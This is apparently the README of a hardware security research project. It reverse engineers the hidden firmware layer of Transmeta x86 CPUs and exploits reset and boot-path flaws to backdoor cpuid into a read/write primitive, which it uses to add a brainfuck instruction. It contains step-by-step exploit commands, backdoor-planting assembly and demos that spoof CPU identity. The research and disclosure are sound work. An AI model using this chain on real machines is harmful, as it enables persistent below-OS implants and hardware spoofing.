# brainfuck-inside

x86 CPUs have gone nearly 50 years without a native machine instruction for
executing brainfuck programs, a limitation that holds back the progress of
humanity.

In `brainfuck-inside`, we exploit a family of x86 processors to gain arbitrary
code execution in the layer underneath the visible CPU, and install a new `bf`
machine instruction to the x86 ISA, finally giving users the long-withheld
***hardware-accelerated brainfuck***.

![an undefined x86 opcode running a Brainfuck program on a Transmeta CPU](bf/demo.webp)

With an x86-native brainfuck instruction unlocked, we
hope other silicon vendors will follow suit to deliver the performance
gains consumers have been demanding, and usher in a new era of
computational possibility.

## The short version

Brainfuck is a programming language that uses only the characters `><+-.,[]`.
`brainfuck-inside` exploits a family of x86 CPUs to modify the CPU's internal
firmware to create a new `bf` x86 machine instruction (same as `mov`, `add`,
`push`, `pop`, etc. — the low-level fundamental operations on the CPU).  This
lets you run an entire brainfuck program with a single processor instruction in
assembly — hardware accelerated brainfuck.

## The long version

`brainfuck-inside` targets Transmeta CPUs, which are designed with a proprietary
VLIW architecture.  A software translator inside the processor, the "Code
Morphing Software", rewrites the running x86 into native VLIW code on the fly,
similar to how microcode implements the individual x86 instructions on modern
CPUs.  Like microcode, the VLIW side of the CPU is proprietary, undocumented,
locked down, and walled-off from the x86 side of the CPU.  Unlike microcode, in
the 25 years since release, the VLIW code has never been compromised.

Linus Torvalds, who worked extensively on the design of these CPUs, described
the underlying VLIW layer as "like the Intel microcode update, except on
steroids", and when asked about the possibility of modifying the VLIW side,
emphatically explained that "you *cannot* do that", and "it's not even an option
since Transmeta has never released enough details to do it
anyway."[^1]

This seemed like a good enough reason to do it, and that is how this project
began.

We reverse engineered [the native VLIW instruction set](isa/README.md)
and its [custom hardware](hardware/README.md), built [a
disassembler](#the-disassembler), [assembler](#the-assembler), and
[emulator](#the-emulator) for the ISA, located [the decoder](decoder/README.md)
and dispatch tables that implement the x86 instruction set, worked out [when
interpreted x86 is promoted to translation](promotion/README.md), mapped [the
model-specific register space](msr/README.md), unpacked [the flash
layout](flash/README.md) and [the signed update container](update/README.md),
found [an embedded in-circuit emulator](ice/README.md), reconstructed the
emulated [x86 paging](paging/README.md) over the firmware-filled hardware TLB,
traced device transfers to [a software DMA handler](dma/README.md), took apart
[System Management Mode](smm/README.md), decoded [the on-disk translation
database](ptt/README.md), and resolved [the indirect channels to CPU-private
memory](sidechannel/README.md).

Which turned up some [vulnerabilities](#vulnerabilities).

So we exploited [the warm-boot path](#the-warm-reset-exposure), where a write to
the x86 virtual northbridge can be made to expose a sliver of CPU-private
memory consumed by the VLIW side when restarting the guest, so that a payload
can [hook the native boot chain](#the-boot-chain-and-code-execution) before
the firmware runs, which we used to backdoor [a read/write
primitive](#backdooring-a-readwrite-primitive) into guest ring-3, from
which we synthesize [an entirely new x86
instruction](#synthesizing-a-new-x86-instruction) by patching the CPU’s opcode
dispatch table to point to a VLIW payload built from the custom ISA
disassembler/assembler/emulator.

Modifying the CPU’s now-reverse-engineered internal firmware lets you do
[effectively anything](#demos), so we closed the last remaining shortcoming of
the ancient x86 architecture by adding [a brainfuck machine
instruction](#synthesizing-a-new-x86-instruction) to the CPU.  This extension
brings the x86 architecture into the modern era, and establishes a foundation
for the next several decades of processor innovation.

## Contents

- [The target](#the-target)
- [The challenge](#the-challenge)
- [The beginning](#the-beginning)
- [Reverse engineering](#reverse-engineering)
- [The disassembler](#the-disassembler)
- [The assembler](#the-assembler)
- [The emulator](#the-emulator)
- [Vulnerabilities](#vulnerabilities)
- [The warm-reset exposure](#the-warm-reset-exposure)
- [The boot chain and code execution](#the-boot-chain-and-code-execution)
- [Serial command and control](#serial-command-and-control)
- [Backdooring a read/write primitive](#backdooring-a-readwrite-primitive)
- [Synthesizing a new x86 instruction](#synthesizing-a-new-x86-instruction)
- [Putting it together](#putting-it-together)
- [Demos](#demos)
- [Tools](#tools)
- [References](#references)
- [Author](#author)

## The target

Transmeta was one of the most watched startups of the dot-com era. Founded in
1995, it spent five years building its processors in near-total secrecy.  It was
bankrolled by billionaires, backed by Microsoft co-founder Paul Allen, employed
Linus Torvalds as an R&D lead, and promised x86 performance at a fraction of the
power by moving the hard parts of the CPU into software.  They unveiled their
first chip in January 2000 and shipped CPUs in a few million machines, but their
debut fizzled, five years later they stopped making processors, and four years
after that, the company was gone.

On the surface, Transmeta CPUs *are* x86 processors just like Intel's or AMD's —
they boot a stock BIOS, run unmodified Windows and Linux, and implement x86, all
the way down to paging, interrupts, segmentation, and system management mode,
and nothing running on the processor can tell the difference.

But underneath, their CPUs are built on a VLIW (very long instruction word) core
running a proprietary instruction set and a firmware layer called "Code
Morphing Software" (CMS) that translates x86 into native code as the x86 machine
above it runs. The CMS reserves a slice of DRAM for itself and hides that slice
from everything else — the user, the operating system, the entire x86 side, and
even other peripherals attached to the system bus.  CMS executes from this
walled-off memory, and from there interprets the x86-side instructions one at a
time.

## The challenge

We can run arbitrary code on the processor — that part's easy, because in every
practical sense, these are x86 processors, and if we own the box, we control
what runs.

The problem is everything we can run on the CPU runs in the x86 "guest" that
the CMS emulates.  If we run an application, it's x86 code stuck in the guest.
If we exploit the operating system, we're now at ring-0 access, stuck in the x86
guest.  If we exploit System Management Mode, the most privileged mode of
execution in x86 processors, we get to ring "minus 2", and are still stuck in
ring minus-2 of the x86 guest.  If we get into the BIOS or UEFI shell or
firmware implants — it's all just code being emulated by the processor's Code
Morphing Software, and we still don't control the VLIW instructions actually
executing on the CPU.  Even hardware attacks with malicious DMA cards fail,
because the CPU northbridge is emulated by the CMS, and quietly hides itself
even from direct hardware access to the CPU memory.

That CMS boundary has never been fully reverse engineered or exploited: anything
we run on the CPU runs on the x86 side, and there is no known way to break
through the CMS layer to get code running on the VLIW side.  The only way
through is a vulnerability in the CMS itself.

But to find a vulnerability in the CMS and get to the VLIW side, we first need
to understand the CMS, but the CMS looks like this:

```text
00114740: 00 00 00 00 01 a2 38 10 23 67 03 03 89 f1 07 04  ......8.#g......
00114750: 7b 1f 0b 05 01 08 36 50 9f 7f 89 13 37 7f 86 53  {.....6P....7..S
00114760: 00 00 00 00 60 26 3a 10 03 61 0a 46 b3 d4 08 04  ....`&:..a.F....
00114770: 00 00 00 00 03 a3 3f 16 8f 3a 80 46 79 15 3b 04  ......?..:.Fy.;.
00114780: f6 28 02 aa 02 a3 3f 76 03 00 80 14 7b 3f 89 53  .(....?v....{?.S
00114790: 03 00 80 14 8a 6c 73 24 03 00 80 14 00 7f a7 53  .....ls$.......S
```

Effectively a bunch of unknown bytes executing a proprietary unpublished VLIW
instruction set, with no documentation, no symbols, no gdb, no objdump, no
Ghidra, no IDA — from a company that folded more than fifteen years ago.

So before we can even start looking for a way out, we need to reverse engineer
the ISA, to get the CMS from an indecipherable stream of bytes, into:

```asm
114740  LSU   ld_2.b     %r31,[%r34]  ; sel=49  ; x86 byte, guest TLB
114740  ALU0  addi       %r34,%r34,1            ; x86 EIP += 1
114750  ALU1  scaled_index %r44,%r31,%r30       ; row base + byte*4
114760  LSU   ld_2       %r35,[%r44]  ; sel=20  ; handler word, CMS RAM
114770  ALU1  wrsr       sr58,%r35              ; -> link register
114770  ALU0  andi_2.c   %sink,%r35,3           ; form tag, low 2 bits
114780  ALU0  andi_2.c   %sink,%r35,2           ; tag bit 1 set?
114780  BRU   br.ne      0x1147b0               ; yes -> other form
114790  LSU   sti        [sel13:138],%r44       ; slot address kept
1147a0  BRU   ret                               ; run the handler
```

Something we can actually start working with and make sense of.  Only then can
we reverse engineer the CMS, find the vulnerability that breaks out of our
locked-down x86 sandbox, and get arbitrary code execution on the VLIW side.

## The beginning

To begin, we need to dump and unpack the CMS image.  You can usually grab this
directly from ROM:

```sh
$ cc -O1 -o rom-banks tools/rom-banks.c            # on the part
$ sudo ./rom-banks --out rom                       # rom.bank0.bin through rom.bank3.bin
$ cat rom.bank*.bin > rom.bin                      # the four banks as one 2 MB ROM image
$ python3 tools/unpack452 rom.bin cms-4.5.2.image  # finds the container and inflates it
```

Alternatively, if you don't have a Transmeta CPU on hand, you can get a CMS
binary blob by extracting one from a vendor update file, which [the references
chapter](references/README.md#firmware-images) walks through; this lets you
follow along without an elaborate lab setup or physical Transmeta platform.

## Reverse engineering

### The lab

- [Research design](design/README.md): an autonomous agent fleet driving the hardware lab bench
- [Library](library/README.md): the various lab systems and the firmware images

### The CPU

- [Hardware](hardware/README.md): the VLIW silicon — register file, special registers, caches, x86 segments, the on-die north bridge
- [DMA](dma/README.md): the emulated DMA engine
- [Flash](flash/README.md): ROM geometry, banks, boot loader self-check

### The ISA

- [Native instruction set](isa/README.md): 64- and 128-bit bundles, 64 registers, per-slot opcodes, memory-space selectors
- [Disassembler](disassembler/README.md): disassembling a CMS image into native VLIW listings
- [Assembler](assembler/README.md): assembling VLIW instructions into native bundles
- [Emulator](emulator/README.md): emulating native VLIW code

### The CMS

- [x86 decoder](decoder/README.md): CMS's x86 interpreter and its table of opcode handlers
- [Promotion](promotion/README.md): when interpreted x86 becomes translated native code
- [Performance](performance/README.md): performance impact of modifying the x86 promotion threshold
- [Model-specific registers](msr/README.md): the `8086_xxxx` control surface
- [Firmware updates](update/README.md): the signed container and its DSA signature
- [In-circuit emulator](ice/README.md): an arbitrary physical read/write debug channel
- [Paging](paging/README.md): x86 paging over a software-filled hardware TLB
- [Persistent translation](ptt/README.md): the on-disk translation database
- [System Management Mode](smm/README.md): SMM emulation, the lock bit, and code execution
- [Side channels](sidechannel/README.md): what a guest can observe about CMS side effects

### The evidence

- [Proofs](poc/README.md): the proof-of-concept scripts
- [Demos](demos/README.md): exploit demos

## The disassembler

The [`disassembler/`](disassembler/README.md) is the product of the ISA reverse
engineering above.  It turns a CMS image into native instruction listings with
the [`cms-dis`](tools/cms-dis) tool.[^2]

```sh
$ python3 tools/cms-dis cms-4.5.2.image 0x0f9970-0x0f99b0 --no-words
```

```asm
0f9970  ALU1  shri       %r44,%r58,12  ; shift right
0f9978  LSU   ld         %r37,[%r36]  ; sel=20  ; load
0f9978  ALU1  rdsr2      %sink,sr44  ; read a special register
0f9980  ALU0  addi       %r34,%r37,1  ; add immediate
0f9980  BRU   br.ne      0x0f9a30  ; branch if not equal
0f9988  LSU   st         [%r39],%r38  ; sel=28  ; store
0f9988  ALU1  sub        %sink,%r35,%zero  ; compare
0f9990  LSU   st         [%r36],%r34  ; sel=28  ; store
0f9990  BRU   br.eq      0x0f9a90  ; branch if equal
0f99a0  ALU1  or         %r41,%r26,%zero  ; register move
0f99a0  BRU   call       0x0fd980  ; call
```

## The assembler

The [`assembler/`](assembler/README.md) builds native VLIW instructions into a
binary payload, such as the brainfuck example above.

The `cms-asm` tool is used to translate VLIW assembly into its binary form:

```sh
$ echo '
ALU1 or   %r43,%r6,%zero
ALU1 or   %r35,%r3,%zero
ALU1 or   %r44,%r7,%zero
ALU1 sub  %sink,%r1,%zero
ALU1 ori  %r46,%zero,1
ALU1 add  %r41,%r43,%r25' \
| python3 tools/cms-asm
```

```asm
138ac6ff d4b00000    ; ALU1  or   %r43,%r6,%zero
1388c3ff d4b00000    ; ALU1  or   %r35,%r3,%zero
138b07ff d4b00000    ; ALU1  or   %r44,%r7,%zero
170f81ff d4b00000    ; ALU1  sub  %sink,%r1,%zero
13bbbf01 d4b00000    ; ALU1  ori  %r46,%zero,1
100a6b67 d4b00000    ; ALU1  add  %r41,%r43,%r25
```

## The emulator

[`emulator/`](emulator/README.md) emulates native VLIW operations, on an
ordinary machine with no Transmeta CPU, which lets payloads be tested before
they are deployed to the target.  `cms-emu` takes bundles from a CMS image or
payload, and reports the port writes and register file changes after execution.

As an example, [`demos/pi/`](demos/pi/README.md) computes pi in VLIW native
instructions and prints it out the serial port:

```sh
$ python3 tools/cms-asm build demos/pi/pi.asm --out pi.bin
$ python3 tools/cms-emu payload pi.bin --base 0x57270 --inf
```

```text
  057298  st sel28 00200000 -> 3eb00000 = 24924924
  0572a0  st sel28 00200000 -> 3eb00000 = 00000003
  057308  st sel28 00200000 -> 3eb00000 = 3243f6a8
  0575e0  out 03f8 <- 00000033 '3' w1
  0575e0  out 03f8 <- 0000002e '.' w1
  0575e0  out 03f8 <- 00000031 '1' w1
  0575e0  out 03f8 <- 00000034 '4' w1
  0575e0  out 03f8 <- 00000031 '1' w1
  0575e0  out 03f8 <- 00000035 '5' w1
  0575e0  out 03f8 <- 00000039 '9' w1
  0575e0  out 03f8 <- 00000032 '2' w1
  0575e0  out 03f8 <- 00000036 '6' w1
  0575e0  out 03f8 <- 00000035 '5' w1
  0575e0  out 03f8 <- 0000000d '.' w1
  0575e0  out 03f8 <- 0000000a '.' w1
          exit -> 050040, outside the planted region
```

## Vulnerabilities

[`vulnerabilities/`](vulnerabilities/README.md) enumerates the various
vulnerabilities that were discovered during the project, including:

- **[Update auth buffer overflow](vulnerabilities/README.md#pre-authentication-arena-overflow-high)**:
  in the CMS update procedure, a buffer overflow in the authentication checks
  can overwrite ~150K in the arena/heap; exploitation was difficult because we
  lack a memory disclosure primitive.
- **[Missing signature in flash path](vulnerabilities/README.md#flash-program-path-with-no-signature-check-high)**:
  a command nibble reaches the flash programmer with no signature verified.
- **[Unsigned sector erase](vulnerabilities/README.md#unsigned-sector-erase-descriptor-high)**:
  the update parser arms a 64 KB sector erase from an unsigned descriptor record.
- **[TOCTOU in firmware update](vulnerabilities/README.md#check-timeuse-time-payload-gap-critical)**:
  a time-of-check-time-of-use gap in the update verifier, probably exploitable
  for unsigned firmware persistence, but we went with the warm-reset exploit
  instead due to less risk of bricking the limited lab systems.
- **[Reservation-shrink memory exposure](vulnerabilities/README.md#cms-memory-and-smram-exposed-by-shrinking-the-reservation-critical)**:
  a north-bridge write shrinks the CMS DRAM reservation, and exposes
  a small region of CMS-private memory.
- **[SMM code execution](vulnerabilities/README.md#smm-code-execution-critical)**:
  a north-bridge write moves the SMRAM carve-out, allowing hijacking of the SMI
  handler.
- **[Guest-writable resume descriptor](vulnerabilities/README.md#resume-descriptor-is-trusted-critical)**:
  during a CPU warm-reset, the VLIW side uses a weak validity check to follow
  a resume descriptor made guest-writeable when chained with the northbridge
  top-of-memory expansion.

## The warm-reset exposure

The exploit chain begins in the [`reset/`](reset/README.md) path, where a
seemingly minor vulnerability allows guest-write to a north-bridge configuration
register to shrink CMS's memory reservation by a small amount, so the physical
range CMS had reserved becomes ordinary guest DRAM.  Sadly, the revealed
private-memory is nearly entirely empty and unused, with one exception: CMS's
warm-boot resume descriptor lives in the exposed range, and on boot the native
loader reads a resume descriptor, does a weak magic-number validation, and
branches to a guest-controlled address from the descriptor.  **By forging the
descriptor, a malicious guest controls where the VLIW loader branches on boot**:

```asm
050010  BRU   br     0x050020               ; the trampoline's entry
050020  ALU1  sub    %sink,%r40,%zero       ; the only test on the resume address
050028  BRU   br.eq  0x050040               ; zero -> the cold-boot path below
050030  ALU1  wrsr   sr58,%r40              ; resume: guest-written %r40 becomes the link
050030  BRU   br     0x057270               ; -> the planted payload
050040  ALU0  addil  %r55,%zero,0xffff2ea0  ; cold path: the source window in flash
050050  ALU0  addil  %r53,%zero,0xffff46cc  ; its end
050058  ALU0  addil  %r54,%zero,0x000500a4  ; the destination in low memory
050060  LSU   ld_2   %r40,[%r55]  sel=1     ; the copy loop reads the first word
```

## The boot chain and code execution

Reverse-engineering the VLIW [`boot/`](boot/README.md) path maps the VLIW stages
from power-on to the first emulated x86 instruction. The malicious hook from
the warm-reset exposure persists itself through each subsequent stage of VLIW
startup, by incrementally rewriting the next VLIW stage hand-off branch, until the CMS has
completely decompressed itself into memory:

```asm
052910  ALU1  wrsr   sr58,%r27            ; the inflater's result becomes the link register
052910  ALU0  addil  %r1,%r25,0x00000438  ; a cell in the structure it hands on
052928  LSU   ld     %r4,[%r1]  sel=20    ; read it
052930  ALU0  andi   %r2,%r4,-5           ; clear one bit
052930  ALU1  shli   %r3,%r30,2           ; and fold a field in beside it
052938  ALU1  or     %r0,%r2,%r3
052948  LSU   st     [%r1],%r0  sel=28    ; write it back
052950  BRU   ret                         ; a store over this instruction redirects stage four
```

## Serial command and control

At this stage we dropped in a basic command and control interface over 
[`serial/`](serial/README.md), to enable dynamic analysis and debugging of more
robust payloads.  The serial payload was developed by reverse engineering the
VLIW emulation of port 0x3f0 and the UART at 0x3f8:

```sh
python3 -c "f=open('hello-at-base.bin','wb'); f.truncate(0x57270); f.seek(0x57270); f.write(open('serial/hello.bin','rb').read())"
python3 tools/cms-dis hello-at-base.bin 0x057290-0x0572d8 --code-start 0x57270 --data-start 0x577b0
```

```asm
057290  ALU0  addil  %r39,%zero,0x11111111  ; a marker, so a capture can be read against it
057298  ALU0  addil  %r43,%zero,0x000003f0  ; the Super I/O configuration port
0572a0  ALU0  addil  %r25,%zero,0x00000051  ; the unlock byte
0572b0  LSU   st.b   [%r43],%r25  sel=10    ; mimic x86 OUT
0572b8  ALU0  addil  %r44,%zero,0x00000040  ; 64, the delay count
0572c0  ALU1  subi   %r44,%r44,1            ; the loader's delay loop
0572c8  BRU   br.ne  0x0572c0               ; spin to zero before the next write
0572d0  ALU0  addil  %r25,%zero,0x00000023  ; then the next byte
```

The initial "hello world" prototype was extended to a simple echo server, before
adding the ability to read and write CMS private data, halt, resume, remove and
relocate hooks, etc.

## Backdooring a read/write primitive

Using the serial C&C tools for dynamic reverse engineering of the CMS runtime
eventually yielded the x86 dispatch loop, where the x86 decode table and the
opcode handlers sit.  With those in hand, the serial C&C can be dropped in favor
of a runtime x86 backdoor.  Using the boot hooks to chain until the CMS
completes decompression, the hook installs a runtime modification to the CMS
[`cpuid/`](cpuid/README.md) handler, which gives the ability to read and write
CMS-private memory by issuing x86 `cpuid` instructions from the guest,
effectively **backdooring x86 `cpuid` to open a hole to the CMS-private memory
directly to x86 userland**.

```sh
$ python3 tools/cms-dis cms-4.5.2.image 0x0a8470-0x0a84a8
```

```asm
0a8470  ALU0  addil  %r60,%r0,0x7f7a0000  ; EAX rebased: leaf - 0x80860000
0a8478  ALU0  addi   %r25,%r25,-112       ; the table's base, less its header
0a8478  ALU1  shli   %r35,%r60,4          ; 16 bytes per leaf
0a8480  ALU1  add    %r34,%r35,%r25       ; %r34 = the CMS address the leaf selects
0a8490  ALU0  addi   %r39,%r34,12         ; the fourth word's address
0a8490  ALU1  addi   %r40,%r34,4          ; the second word's
0a8498  LSU   ld     %r0,[%r34]  sel=4    ; -> EAX
0a8498  ALU1  addi   %r38,%r34,8          ; the third word's
0a84a0  LSU   ld     %r3,[%r40]  sel=4    ; -> EBX   (stock)
0a84a0  ALU1  sub    %sink,%r26,%zero
```

With the backdoor installed, reading and patching the CMS can be done entirely
from within the x86 guest.

Reading the `0f 37` decode-table entry at CMS `0x18e5d0`:

```asm
; read CMS 0x18e5d0  ->  leaf = 0x80860000 + (0x18e5d0 >> 2) = 0x808c3974
    mov   eax, 0x808c3974
    cpuid                      ; 0f a2
    ; eax = [0x18e5d0], ebx = [0x18e5d4], ecx = [0x18e5d8], edx = [0x18e5dc]
```

Or modifying the same entry:

```asm
; write CMS 0x18e5d0  <-  0x001b2f00   (the planted handler's base)
    mov   eax, 0x808c3974      ; address 0x18e5d0, as above
    mov   ebx, 0x001b2f00      ; the word to store
    cpuid                      ; 0f a2  ->  [0x18e5d0] = ebx
```

## Synthesizing a new x86 instruction

With the `cpuid` backdoor in place, dynamic modification of the CMS finally
becomes straightforward.  Using the `cpuid` read/write primitive, we modify the
x86 decode table to add a new handler at the previously undefined opcode `0f
37`.

The obvious choice for the new instruction is the one x86 has been sorely
lacking since its original design: a machine instruction for running brainfuck
in the hardware.  In [`bf/`](bf/README.md), we design a complete brainfuck
interpreter in the custom Transmeta VLIW ISA running underneath the visible x86.

Underneath, the `bf` instruction is implemented in the CPU VLIW, with a
fetch/dispatch, output-store, loop branch, etc.:

```asm
1b2f68  add    %r41,%r43,%r25   ; program pointer + DS base
1b2f78  ld_2.b %r40,[%r41]      ; load the Brainfuck byte (sel=48)
1b2f88  zxtb   %r39,%zero,%r40  ; keep its low 8 bits
1b2f90  sub    %sink,%r39,%zero ; is it the NUL terminator?
1b2f98  br.eq  0x1b3340         ; yes -> done
1b2fa0  addi   %r43,%r43,1      ; advance the program pointer
```

```asm
1b30f0  add    %r41,%r35,%r25  ; tape pointer + DS base
1b3100  ld_2.b %r39,[%r41]     ; load the current cell (sel=48)
1b3110  zxtb   %r40,%zero,%r39 ; the 8-bit value
1b3118  add    %r41,%r44,%r10  ; output pointer + ES base
1b3128  st.b   [%r41],%r40     ; store the byte to output (sel=56)
```

```asm
1b3178  ld_2.b %r39,[%r41]      ; load the current cell (sel=48)
1b3188  zxtb   %r40,%zero,%r39  ; the 8-bit value
1b3190  sub    %sink,%r40,%zero ; cell == 0 ?
1b3198  br.ne  0x1b3318         ; nonzero -> enter the loop body
```

The VLIW `bf` engine then gets deployed into the CMS x86 opcode handler through
the `cpuid` backdoor:

```asm
; --- first bundle: bf engine loads esi to program counter ---

    mov   eax, 0x808ccbc0      ; CMS 0x1b2f00, word 0/274
    mov   ebx, 0x138ac6ff      ; ALU1 or %r43,%r6,%zero
    cpuid                      ; 0f a2  ->  [0x1b2f00] = ebx

    mov   eax, 0x808ccbc1      ; CMS 0x1b2f04, word 1/274
    mov   ebx, 0xd4800003      ; the header and commit bit
    cpuid

;   ... words 2 through 271 ...

; --- last bundle: dispatch loop exit ---

    mov   eax, 0x808cccd0      ; CMS 0x1b3340, word 272/274
    mov   ebx, 0x800228e0      ; BRU br 0x114700
    cpuid

    mov   eax, 0x808cccd1      ; CMS 0x1b3344, word 273/274
    mov   ebx, 0x738026ff      ; ALU0 or %r0,%r38,%zero
    cpuid

; --- redirect undefined opcode to implanted handler ---

    mov   eax, 0x808c3974      ; CMS 0x18e5d0, the 0f 37 decode-table slot
    mov   ebx, 0x001b2f00      ; handler base, replacing #UD handler 0x00101228
    cpuid                      ; 0f 37 is now a new machine instruction
```

And with this, we can start with the standard brainfuck `Hello World`:

```brainfuck
++++++++[>++++[>++>+++>+++>+<<<<-]>+>+>->>+[<]<-]>>.>---.+++++++..+++.>>.<-.<.+++.------.--------.>>+.>++.
```

And now run it from x86 with our new x86 `bf` machine instruction:

```asm
; bf   esi=program  ebx=tape  edi=output  ecx=budget  ->  eax=steps
    lea   esi, [hello_bf]
    lea   ebx, [tape]          ; 30000 zeroed cells
    lea   edi, [outbuf]
    xor   ecx, ecx             ; 0 = run to completion
    bf                         ; the new instruction — assembles to 0f 37
    ; eax = 906 steps; the output is in edi/outbuf
```

To get:

```
Hello World!
```

And so, after 25 years of secrecy, one company bankruptcy, a handful of hardware
vulnerabilities, and an entirely impractical amount of reverse engineering, we
are finished.

The future of computing is here.

## Putting it together

Put everything above together to unlock a hardware-accelerated `bf` instruction
on a Transmeta x86 CPU, and finally embrace this historic milestone in processor
architecture:

1. Read the boot ROM with [`rom-banks`](tools/README.md#rom-banks).
2. Feed the ROM to [`unpack452`](tools/README.md#unpack452) for the CMS image.
3. Hand that image and the window to [`cms-plant`](tools/README.md#cms-plant)
   for the ladder that arms the `cpuid` primitive.
4. Turn the handler binary into a manifest with
   [`build-payload`](tools/README.md#build-payload).
5. Open CMS's reservation with the [`tom-shrink`](poc/tom-shrink/README.md) vulnerability.
6. Load the boot-ladder payload with [`band-write`](tools/README.md#band-write).
7. Aim the VLIW warm reset at the ladder with
   [`resume-plant`](poc/resume-plant/README.md).
8. Plant the handler and the decode-table word using the `cpuid` primitive with
   [`cms-mem`](tools/README.md#cms-memc).
9. Call the new instruction with [`bf.c`](bf/bf.c).

```sh
# read the CMS ROM
cc -O1 -o rom-banks tools/rom-banks.c                        # build the rom-dump tool
sudo ./rom-banks --out rom --loader loader.bin               # dump the rom banks

# compose the payloads
cat rom.bank?.bin > rom.bin                                  # the banks in order
python3 tools/unpack452 rom.bin cms.image                    # emulate the rom unpacker
python3 tools/cms-plant blocks --image cms.image \
    --loader loader.bin --hook 0x052950 \
    --patch write > blocks.manifest                          # the boot-ladder that arms CPUID
python3 tools/build-payload from-binary bf/handler.bin \
    --base 0x1b2f00 > engine.manifest                        # the 'bf' instruction handler

# backdoor cpuid
sudo python poc/tom-shrink/tom-shrink --expose 0x0080 --hold # exploit the tom-shrink vuln.
sudo python tools/band-write commit blocks.manifest          # deploy the ladder payload
sudo python poc/resume-plant/resume-plant --plant 0x57270    # forge the warm-reset descriptor
sudo reboot                                                  # reboot to hook the CMS

# install the 'bf' handler
cc -O1 -o cms-mem tools/cms-mem.c                            # build the read/write tools
cc -O1 -o bf bf/bf.c                                         # build the bf caller
./cms-mem --plant engine.manifest                            # install the bf handler
./cms-mem --plant engine.manifest --verify                   # verify
./cms-mem 0x18e5d0 --write 0x001b2f00                        # reroute the decode
./bf bf/hello.b                                              # "Hello World!\n"
```

## Demos

***VLIW memory tampering:***

Using the backdoored `cpuid` instruction to read and write the VLIW private
memory space:

![an unprivileged program hexdumping CMS's private memory](demos/cms-dump/demo.webp)

***CPU forgery:***

Getting the processor to report a false brand and speed to the operating system
— in this case, a Genuine Intel CPU running at 10 terahertz:

![CPUID reporting a GenuineIntel i9-9900K at 10 THz](demos/cpu-forgery/demo.webp)

***Rewiring the instruction set:***

Modify the CPU's internal handler for the x86 `imul` machine instruction,
pointing it to `sub` instead, causing every CPU multiplication to instead
subtract:

![a C program printing zero for 1 * 1, 2 * 2 and 100 * 100](demos/opcode-swap/demo.webp)

The platform can stay running even through radical instruction rewiring due to
CMS [`promotion/`](promotion/README.md).

---

| demo | description |
|---|---|
| [Multiplication that subtracts](demos/opcode-swap/README.md) | reroute `IMUL` to the subtract handler, so `1 * 1`, `2 * 2` and `100 * 100` all print zero |
| [A GenuineIntel i9 at 10 THz](demos/cpu-forgery/README.md) | rewrite CMS's `CPUID` tables to mirror an Intel Core i9 at ten terahertz |
| [A new x86 instruction](bf/README.md) | an undefined two-byte opcode is changed to a brainfuck interpreter |
| [The new instruction under a debugger](demos/bf-gdb/README.md) | single-stepping the 'bf' instruction in gdb |
| [Hexdumping the firmware's private memory](demos/cms-dump/README.md) | a small pre-boot patch removes a range check, to get `cpuid` to read CMS-private memory |
| [pi in native VLIW](demos/pi/README.md) | compute pi in the native VLIW instruction set and print it to the serial port |

## Tools

- [`cms-dis`](tools/README.md#cms-dis): disassembles a CMS image into native VLIW listings
- [`cms-asm`](tools/README.md#cms-asm): assembles native bundles from asm source
- [`cms-emu`](tools/README.md#cms-emu): emulate a VLIW image or payload
- [`cms-map`](tools/README.md#cms-map): finds the addresses/values needed for backdooring `CPUID`
- [`cms-plant`](tools/README.md#cms-plant): composes the payload that backdoors the `CPUID` instruction
- [`cms-patch`](tools/README.md#cms-patch): derives the address/values needed for the various demos
- [`bootchain`](tools/README.md#bootchain): disassembles the boot loader's various stages
- [`rom-banks`](tools/README.md#rom-banks): reads the boot ROM off a platform
- [`install-insn`](tools/README.md#install-insn): repoint a CMS decode entry to install a new x86 instruction
- [`build-payload`](tools/README.md#build-payload): converts payload bytes to the manifest used by `install-insn`
- [`band-write`](tools/README.md#band-write): stores a manifest into the CMS
- [`promotion-bound`](tools/README.md#promotion-bound): reads or sets how many times CMS interprets a code site before translating it
- [`cms-mem.c`](tools/README.md#cms-memc): read/write CMS memory from a guest process
- [`cms-mem.sh`](tools/README.md#cms-memsh): `cms-mem` over a remote connection
- [`cms-rw`](tools/README.md#cms-rw): drives and validates the `cms-mem` calls
- [`unpack452`](tools/README.md#unpack452): rebuilds the CMS image from a vendor firmware-update file by emulating the image's unpacker

## References

`brainfuck-inside` was assisted by patents, vendor documentation, academic
papers, and the ancient lore of everyone who took these parts apart before us.
The complete list is under [references](references/README.md).

## Author

`brainfuck-inside` is a research effort from Christopher Domas ([@xoreaxeaxeax](https://x.com/xoreaxeaxeax)).

![logo](assets/logo.png)

[^1]: Linus Torvalds, linux-kernel mailing list, June 20, 2003:
    <https://lkml.org/lkml/2003/6/20/102>

[^2]: The listings in this document use CMS 4.5.2. [References](references/README.md#firmware-images)
    describes how to obtain that image.
